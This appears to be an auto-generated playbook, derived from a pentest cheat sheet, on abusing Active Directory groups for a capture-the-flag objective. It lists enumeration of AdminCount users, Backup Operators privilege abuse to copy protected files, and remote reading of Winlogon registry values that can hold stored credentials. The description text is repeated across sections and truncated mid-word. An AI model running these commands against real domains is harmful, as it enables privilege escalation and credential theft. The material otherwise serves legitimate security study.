# Active Directory - Groups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D3C573F5A7BFB9DA`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-adds-groups.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-groups.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

If you do not want modified ACLs to be overwritten every hour, you should change ACL template on the object CN=AdminSDHolder,CN=System or set adminCount attribute to 0 for the required object. The AdminCount attribute is set to 1 automatically when a user is assigned to any privileged group, but it is never automatically unset when the user is removed from these group(s). Find users with AdminCount=1.

## Concept

If you do not want modified ACLs to be overwritten every hour, you should change ACL template on the object CN=AdminSDHolder,CN=System or set adminCount attribute to 0 for the required object. The AdminCount attribute is set to 1 automatically when a user is assigned to any privileged group, but it is never automatically unset when the user is removed from these group(s). Find users with AdminCount=1.

## Objective

Reproduce the documented solution for Active Directory - Groups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Dangerous Built-in Groups Usage
- Backup Operators Group
- Backup Operators Group (command 2)
- Backup Operators Group (command 3)

## Tools

python, john, crackmapexec

## Phases

### analysis: Dangerous Built-in Groups Usage

If you do not want modified ACLs to be overwritten every hour, you should change ACL template on the object CN=AdminSDHolder,CN=System or set adminCount attribute to 0 for the required object. The AdminCount attribute is set to 1 automatically when a user is assigned to any privileged group, but it is never automatically unset when the user is removed from these group(s). Find users with AdminCount=1.

```bash
netexec ldap {target_ip} -u username -p password --admin-count
# or
bloodyAD --host {target_ip} -d example.lab -u john -p pass123 get search --filter '(admincount=1)' --attr sAMAccountName
# or
python ldapdomaindump.py -u example.com\john -p pass123 -d ';' {target_ip}
jq -r '.[].attributes | select(.adminCount == [1]) | .sAMAccountName[]' domain_users.json
# or
Get-ADUser -LDAPFilter "(objectcategory=person)(samaccountname=*)(admincount=1)"
Get-ADGroup -LDAPFilter "(objectcategory=group) (admincount=1)"
# or
([adsisearcher]"(AdminCount=1)").findall()
```

### analysis: Backup Operators Group

Members of the Backup Operators group can back up and restore all files on a computer, regardless of the permissions that protect those files. Backup Operators also can log on to and shut down the computer. This group cannot be renamed, deleted, or moved. By default, this built-in group has no members, and it can perform backup and restore operations on domain controllers. This groups grants the following privileges : SeBackup privileges SeRestore privileges Get members of the group: Windows/Lin

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll

Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

### analysis: Backup Operators Group (command 2)

Members of the Backup Operators group can back up and restore all files on a computer, regardless of the permissions that protect those files. Backup Operators also can log on to and shut down the computer. This group cannot be renamed, deleted, or moved. By default, this built-in group has no members, and it can perform backup and restore operations on domain controllers. This groups grants the following privileges : SeBackup privileges SeRestore privileges Get members of the group: Windows/Lin

```bash
Copy-FileSeBackupPrivilege C:\Users\Administrator\flag.txt C:\Users\Public\flag.txt -Overwrite
```

### analysis: Backup Operators Group (command 3)

Members of the Backup Operators group can back up and restore all files on a computer, regardless of the permissions that protect those files. Backup Operators also can log on to and shut down the computer. This group cannot be renamed, deleted, or moved. By default, this built-in group has no members, and it can perform backup and restore operations on domain controllers. This groups grants the following privileges : SeBackup privileges SeRestore privileges Get members of the group: Windows/Lin

```bash
$reg = [Microsoft.Win32.RegistryKey]::OpenRemoteBaseKey('LocalMachine', 'dc.htb.local',[Microsoft.Win32.RegistryView]::Registry64)
$winlogon = $reg.OpenSubKey('SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon')
$winlogon.GetValueNames() | foreach {"$_ : $(($winlogon).GetValue($_))"}
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-adds-groups.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-groups.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
